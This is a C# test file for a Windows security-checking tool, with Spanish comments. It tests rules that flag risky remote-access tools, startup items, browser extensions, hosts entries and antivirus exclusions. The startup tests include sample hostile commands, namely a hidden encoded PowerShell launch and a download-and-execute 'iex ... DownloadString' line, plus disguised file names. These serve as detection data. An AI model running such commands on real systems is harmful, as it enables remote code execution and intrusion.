using Inspyct.Core;
using Inspyct.Core.Rules;

namespace Inspyct.Tests;

/// <summary>Cada regla con un caso bueno, uno dudoso y uno malo. Los datos son inventados.</summary>
public class RuleTests
{
    private static readonly DateTime Now = new(2026, 12, 26, 18, 0, 0);
    private static readonly Signature Ok = new(SignatureState.Signed, "Contoso");
    private static readonly Signature None = new(SignatureState.Unsigned);
    private static readonly string Temp = Path.Combine(Path.GetTempPath(), "x.exe");

    private static Status Worst(IEnumerable<Finding> findings)
    {
        var list = findings.ToList();
        Assert.NotEmpty(list);
        foreach (var finding in list)
            foreach (var text in new[] { finding.Title, finding.Explain }.Concat(finding.Steps))
                foreach (var language in Texts.Languages)
                    Assert.DoesNotContain("[", Texts.Get(language, text));
        Assert.Equal(list.Count, list.Select(f => f.Id).Distinct().Count());
        return list.Min(f => f.Status);
    }

    private static RemoteTool Tool(bool unattended, params RemoteSession[] sessions) => new("anydesk", "AnyDesk", true, unattended, @"C:\a.exe", null, sessions);

    [Fact]
    public void Remote_tools()
    {
        Assert.Equal(Status.Good, Worst(RemoteRules.Tools([])));
        Assert.Equal(Status.Look, Worst(RemoteRules.Tools([Tool(false)])));
        Assert.Equal(Status.Fix, Worst(RemoteRules.Tools([Tool(true)])));
        Assert.Equal(Status.Good, Worst(RemoteRules.Sessions([Tool(false)])));
        Assert.Equal(Status.Look, Worst(RemoteRules.Sessions([Tool(false, new RemoteSession("AnyDesk", Now, null, "123"))])));
    }

    [Fact]
    public void Remote_desktop()
    {
        Assert.Equal(Status.Good, Worst(RemoteRules.RemoteDesktop(new(false, true, []))));
        Assert.Equal(Status.Look, Worst(RemoteRules.RemoteDesktop(new(true, true, []))));
        Assert.Equal(Status.Fix, Worst(RemoteRules.RemoteDesktop(new(true, false, []))));
        Assert.Equal(Status.Look, Worst(RemoteRules.RemoteDesktop(new(false, true, [new("Remote Desktop", Now, null, "pc\\ana (10.0.0.5)")]))));
        Assert.Equal(Status.Good, Worst(RemoteRules.RemoteAssistance(true)));
        Assert.Equal(Status.Good, Worst(RemoteRules.RemoteServices([new("WinRM", "WinRM", false, false)])));
        Assert.Equal(Status.Look, Worst(RemoteRules.RemoteServices([new("WinRM", "WinRM", true, false)])));
    }

    private static AdminData Admin(IEnumerable<SignIn>? signIns = null, IEnumerable<UserCreated>? users = null, params AntivirusExclusion[] exclusions) =>
        new([.. signIns ?? []], Now.AddDays(-20), [.. users ?? []], exclusions);
    private static IEnumerable<SignIn> Failures(int count, int secondsApart) =>
        Enumerable.Range(0, count).Select(i => new SignIn(Now.AddSeconds(i * secondsApart), "ana", "203.0.113.7", false, false));

    [Fact]
    public void Sign_ins()
    {
        Assert.True(RemoteRules.SignIns(null).Single() is { Status: Status.Unknown, NeedsAdmin: true });
        Assert.Equal(Status.Good, Worst(RemoteRules.SignIns(Admin())));
        Assert.Equal(Status.Good, Worst(RemoteRules.SignIns(Admin(Failures(9, 5)))));
        Assert.Equal(Status.Good, Worst(RemoteRules.SignIns(Admin(Failures(12, 3600)))));
        Assert.Equal(Status.Good, Worst(RemoteRules.SignIns(Admin([new(Now, "ana", "127.0.0.1", true, true)]))));
        Assert.Equal(Status.Look, Worst(RemoteRules.SignIns(Admin([new(Now, "ana", "10.0.0.5", true, true)]))));
        Assert.Equal(Status.Look, Worst(RemoteRules.SignIns(Admin(Failures(15, 5)))));
        Assert.Equal(Status.Fix, Worst(RemoteRules.SignIns(Admin(Failures(15, 5).Append(new(Now.AddMinutes(5), "ana", "203.0.113.7", true, false))))));
    }

    [Fact]
    public void Users_and_shares()
    {
        LocalUser ana = new("ana", true, true, false), guest = new("Invitado", false, false, true);
        Assert.Equal(Status.Good, Worst(RemoteRules.Users([ana, guest], null, Now)));
        Assert.Equal(Status.Look, Worst(RemoteRules.Users([ana, ana with { Name = "soporte" }], null, Now)));
        Assert.Equal(Status.Look, Worst(RemoteRules.Users([ana], Admin(users: [new(Now.AddDays(-2), "nuevo", "ana")]), Now)));
        Assert.Equal(Status.Fix, Worst(RemoteRules.Users([ana, guest with { Enabled = true }], null, Now)));
        Assert.Equal(Status.Good, Worst(RemoteRules.Shares([])));
        Assert.Equal(Status.Look, Worst(RemoteRules.Shares([new("fotos", @"C:\fotos", null)])));
        Assert.Equal(Status.Fix, Worst(RemoteRules.Shares([new("fotos", @"C:\fotos", true)])));
    }

    [Fact]
    public void Camera_and_microphone()
    {
        DeviceUse Use(Program? program, DateTime? end) => new(DeviceKind.Camera, "App", program, Now, end);
        Assert.Equal(Status.Good, Worst(PrivacyRules.Uses(DeviceKind.Camera, [])));
        Assert.Equal(Status.Good, Worst(PrivacyRules.Uses(DeviceKind.Camera, [Use(new(@"C:\a.exe", Ok), Now), Use(null, Now)])));
        // Un programa actualizado deja su ruta vieja: no es sospechoso por eso.
        Assert.Equal(Status.Good, Worst(PrivacyRules.Uses(DeviceKind.Camera, [Use(new(@"C:\v1\a.exe", new(SignatureState.Missing)), Now)])));
        Assert.Equal(Status.Look, Worst(PrivacyRules.Uses(DeviceKind.Camera, [Use(new(Temp, new(SignatureState.Missing)), Now)])));
        Assert.Equal(Status.Look, Worst(PrivacyRules.Uses(DeviceKind.Camera, [Use(new(@"C:\a.exe", None), Now)])));
        Assert.Equal(Status.Look, Worst(PrivacyRules.Uses(DeviceKind.Camera, [Use(new(@"C:\a.exe", Ok), null)])));
        Assert.Equal(Status.Good, Worst(PrivacyRules.Sites(Browser())));
        Assert.Equal(Status.Look, Worst(PrivacyRules.Sites(Browser(permissions: [new("Chrome", "Default", SitePermissionKind.Camera, "meet.example")]))));
    }

    private static Autorun Start(string path, string arguments, Signature signature, bool enabled = true) =>
        new(StartSource.RunUser, "Algo", $"{path} {arguments}", arguments, new(path, signature), enabled);

    [Fact]
    public void Startup_items()
    {
        var shell = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        Assert.Equal(Status.Good, Worst(HiddenRules.Autoruns([Start(@"C:\a.exe", "", Ok)])));
        Assert.Equal(Status.Good, Worst(HiddenRules.Autoruns([Start(@"C:\a.exe", "", None, enabled: false)])));
        Assert.Equal(Status.Good, Worst(HiddenRules.Autoruns([Start(@"C:\a.exe", "", new(SignatureState.Missing))])));
        Assert.Equal(Status.Good, Worst(HiddenRules.Autoruns([Start(shell, @"-File C:\Scripts\copia.ps1", Ok)])));
        Assert.Equal(Status.Look, Worst(HiddenRules.Autoruns([Start(@"C:\a.exe", "", None)])));
        Assert.Equal(Status.Fix, Worst(HiddenRules.Autoruns([Start(Temp, "", None)])));
        Assert.Equal(Status.Fix, Worst(HiddenRules.Autoruns([Start(shell, "-w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATw==", Ok)])));
        Assert.Equal(Status.Fix, Worst(HiddenRules.Autoruns([Start(shell, "iex (New-Object Net.WebClient).DownloadString('http://x')", Ok)])));
        Assert.Equal(Status.Fix, Worst(HiddenRules.Autoruns([Start(@"C:\Windows\System32\wscript.exe", $"\"{Path.ChangeExtension(Temp, "vbs")}\"", Ok)])));
    }

    [Fact]
    public void Hidden_things()
    {
        Assert.Equal(Status.Good, Worst(HiddenRules.Unusual([])));
        Assert.Equal(Status.Fix, Worst(HiddenRules.Unusual([new(OddKind.Wmi, "Updater", "powershell ...")])));
        Assert.Equal(Status.Good, Worst(HiddenRules.Running([new(1, new(@"C:\a.exe", None)), new(2, new(Temp, Ok))])));
        Assert.Equal(Status.Look, Worst(HiddenRules.Running([new(1, new(Temp, None)), new(2, new(Temp, None))])));
        Assert.Equal(Status.Good, Worst(HiddenRules.Disguised([])));
        Assert.Equal(Status.Fix, Worst(HiddenRules.Disguised([new(@"C:\factura.pdf.exe", "PDF")])));
        Assert.Equal(Status.Good, Worst(HiddenRules.RecentInstalls([new("App", "", "", Now.AddDays(-3), "")], Now)));
    }

    [Theory]
    [InlineData("factura.pdf.exe", "PDF")]
    [InlineData("foto.JPG   .scr", "JPG")]
    [InlineData("foto\u202Egpj.exe", "?")]
    [InlineData("setup.exe", null)]
    [InlineData("informe.pdf", null)]
    [InlineData("App 1.2.exe", null)]
    public void Disguised_names(string name, string? expected) => Assert.Equal(expected, HiddenRules.LooksLike(name));

    private static BrowserData Browser(BrowserExtension[]? extensions = null, SitePermission[]? permissions = null, BrowserPolicy[]? policies = null, string[]? unreadable = null) =>
        new(["Chrome"], extensions ?? [], permissions ?? [], policies ?? [], unreadable ?? []);

    [Fact]
    public void Browser_extensions_and_permissions()
    {
        BrowserExtension store = new("Chrome", "Default", "aaa", "Notas", true, ExtensionOrigin.Store, false);
        Assert.Equal(Status.Good, Worst(BrowserRules.Extensions(new([], [], [], [], []))));
        Assert.Equal(Status.Good, Worst(BrowserRules.Extensions(Browser([store]))));
        Assert.Equal(Status.Look, Worst(BrowserRules.Extensions(Browser([store with { ReadsEverySite = true }]))));
        Assert.Equal(Status.Fix, Worst(BrowserRules.Extensions(Browser([store with { Origin = ExtensionOrigin.Folder }]))));
        Assert.Equal(Status.Fix, Worst(BrowserRules.Extensions(Browser([store with { Origin = ExtensionOrigin.Forced }]))));
        Assert.Equal(Status.Good, Worst(BrowserRules.Extensions(Browser([store with { Origin = ExtensionOrigin.Folder, Enabled = false }]))));
        Assert.Equal(Status.Unknown, Worst(BrowserRules.Extensions(Browser(unreadable: ["Chrome (Default)"]))));
        Assert.Equal(Status.Good, Worst(BrowserRules.Notifications(Browser())));
        Assert.Equal(Status.Look, Worst(BrowserRules.Notifications(Browser(permissions: [new("Chrome", "Default", SitePermissionKind.Notifications, "ads.example")]))));
        Assert.Equal(Status.Good, Worst(BrowserRules.Policies(Browser())));
        Assert.Equal(Status.Look, Worst(BrowserRules.Policies(Browser(policies: [new("Chrome", "HomepageLocation", "x", false)]))));
        Assert.Equal(Status.Fix, Worst(BrowserRules.Policies(Browser(policies: [new("Chrome", "ExtensionInstallForcelist\\1", "x", true)]))));
    }

    [Fact]
    public void Ports_and_connections()
    {
        Endpoint Listen(string address, Signature s) => new(address, 5000, "0.0.0.0", 0, true, 1, new(@"C:\a.exe", s), "a");
        Assert.Equal(Status.Good, Worst(NetworkRules.Ports([Listen("0.0.0.0", Ok), Listen("127.0.0.1", None)])));
        Assert.Equal(Status.Good, Worst(NetworkRules.Ports([Listen("0.0.0.0", None) with { Program = null }])));
        Assert.Equal(Status.Look, Worst(NetworkRules.Ports([Listen("0.0.0.0", None), Listen("::", None)])));
        Assert.Equal(Status.Look, Worst(NetworkRules.Connections([Listen("10.0.0.2", None) with { Listening = false, RemoteAddress = "203.0.113.7", RemotePort = 443 }])));
    }

    [Fact]
    public void Network()
    {
        Assert.Equal(Status.Good, Worst(NetworkRules.Proxy(new(false, "viejo:80", ""))));
        Assert.Equal(Status.Look, Worst(NetworkRules.Proxy(new(true, "10.0.0.1:8080", ""))));
        Assert.Equal(Status.Look, Worst(NetworkRules.Proxy(new(false, "", "http://x/p.pac"))));
        Assert.Equal(Status.Good, Worst(NetworkRules.Dns(["192.168.0.1"])));
        Assert.Equal(Status.Good, Worst(NetworkRules.Hosts([new("0.0.0.0", "ads.example"), new("192.168.0.2", "host.docker.internal")])));
        Assert.Equal(Status.Look, Worst(NetworkRules.Hosts([new("192.168.0.9", "nas.casa")])));
        Assert.Equal(Status.Fix, Worst(NetworkRules.Hosts([new("203.0.113.7", "www.google.com")])));
        Assert.Equal(Status.Fix, Worst(NetworkRules.Hosts([new("127.0.0.1", "update.microsoft.com")])));
        Assert.Equal(Status.Look, Worst(NetworkRules.Hosts([new("203.0.113.7", "notgoogle.com")])));
        Assert.Equal(Status.Good, Worst(NetworkRules.FirewallRules([new("a", new(@"C:\a.exe", Ok))])));
        Assert.Equal(Status.Look, Worst(NetworkRules.FirewallRules([new("a", new(@"C:\a.exe", None)), new("b", new(@"C:\b.exe", new(SignatureState.Missing)))])));
        Assert.Equal(Status.Good, Worst(NetworkRules.FirewallRules([new("b", new(@"C:\b.exe", new(SignatureState.Missing)))])));
        foreach (var (security, expected) in new[] { (WifiSecurity.Good, Status.Good), (WifiSecurity.NotWifi, Status.Good), (WifiSecurity.Unknown, Status.Unknown), (WifiSecurity.Old, Status.Fix), (WifiSecurity.Open, Status.Fix) })
            Assert.Equal(expected, Worst(NetworkRules.Wifi(security)));
    }

    [Fact]
    public void Antivirus()
    {
        AntivirusProduct defender = new("Windows Defender", true, true, true), other = new("Otro", true, true, false);
        DefenderState state = new(true, true, Now.AddDays(-1), null, null, null, null);
        Assert.Equal(Status.Good, Worst(ProtectionRules.Antivirus([defender], state, Now)));
        Assert.Equal(Status.Good, Worst(ProtectionRules.Antivirus([defender with { Active = false }, other], null, Now)));
        Assert.Equal(Status.Fix, Worst(ProtectionRules.Antivirus([other with { UpToDate = false }], null, Now)));
        Assert.Equal(Status.Fix, Worst(ProtectionRules.Antivirus([], null, Now)));
        Assert.Equal(Status.Fix, Worst(ProtectionRules.Antivirus([defender with { Active = false }], state, Now)));
        Assert.Equal(Status.Fix, Worst(ProtectionRules.Antivirus([defender], state with { RealTime = false }, Now)));
        Assert.Equal(Status.Fix, Worst(ProtectionRules.Antivirus([defender], state with { SignaturesUpdated = Now.AddDays(-8) }, Now)));
        Assert.Equal(Status.Good, Worst(ProtectionRules.Threats([])));
        Assert.Equal(Status.Good, Worst(ProtectionRules.Threats([new(1, "Virus", 5, false, [], Now)])));
        Assert.Equal(Status.Fix, Worst(ProtectionRules.Threats([new(1, "Virus", 5, true, [], Now)])));
    }

    [Theory]
    [InlineData("ExclusionPath", @"D:\Juegos", Status.Look)]
    [InlineData("ExclusionPath", @"C:\", Status.Fix)]
    [InlineData("ExclusionPath", @"C:\Windows\Temp", Status.Fix)]
    [InlineData("ExclusionExtension", ".exe", Status.Fix)]
    [InlineData("ExclusionExtension", "log", Status.Look)]
    [InlineData("ExclusionProcess", @"C:\Program Files\a.exe", Status.Look)]
    public void Exclusions(string property, string value, Status expected) =>
        Assert.Equal(expected, Worst(ProtectionRules.Exclusions(Admin(exclusions: new AntivirusExclusion(property, value)))));

    [Fact]
    public void Exclusions_without_permission()
    {
        Assert.True(ProtectionRules.Exclusions(null).Single() is { Status: Status.Unknown, NeedsAdmin: true });
        Assert.Equal(Status.Good, Worst(ProtectionRules.Exclusions(Admin())));
    }

    [Theory]
    [InlineData(26300, false, 5, Status.Good)]
    [InlineData(26300, false, 60, Status.Look)]
    [InlineData(26100, false, 5, Status.Fix)]
    [InlineData(19045, false, 5, Status.Fix)]
    [InlineData(19044, false, 5, Status.Fix)]
    [InlineData(19045, true, 5, Status.Unknown)]
    [InlineData(29999, false, 5, Status.Unknown)]
    public void Windows_version(int build, bool longSupport, int daysSinceUpdate, Status expected)
    {
        if (build == 19044) build = 18363;
        Assert.Equal(expected, Worst(ProtectionRules.Windows(new("Windows", build, longSupport), Now.AddDays(-daysSinceUpdate), Now)));
    }

    [Fact]
    public void Firewall_and_hardening()
    {
        var on = ProtectionRules.FirewallProfiles.ToDictionary(p => p, _ => true);
        Assert.Equal(Status.Good, Worst(ProtectionRules.Firewall(on, [])));
        Assert.Equal(Status.Fix, Worst(ProtectionRules.Firewall(new Dictionary<int, bool>(on) { [4] = false }, [])));
        Assert.Equal(Status.Good, Worst(ProtectionRules.Firewall(new Dictionary<int, bool>(on) { [4] = false }, ["Otro"])));
        HardeningState good = new(true, true, true, true, true);
        Assert.Equal(Status.Good, Worst(ProtectionRules.Hardening(good)));
        Assert.Equal(Status.Fix, Worst(ProtectionRules.Hardening(good with { UacEnabled = false })));
        Assert.Equal(Status.Look, Worst(ProtectionRules.Hardening(good with { UacPrompts = false })));
        Assert.Equal(Status.Look, Worst(ProtectionRules.Hardening(good with { DiskEncrypted = false })));
        Assert.Equal(Status.Unknown, Worst(ProtectionRules.Hardening(good with { SecureBoot = null })));
    }
}
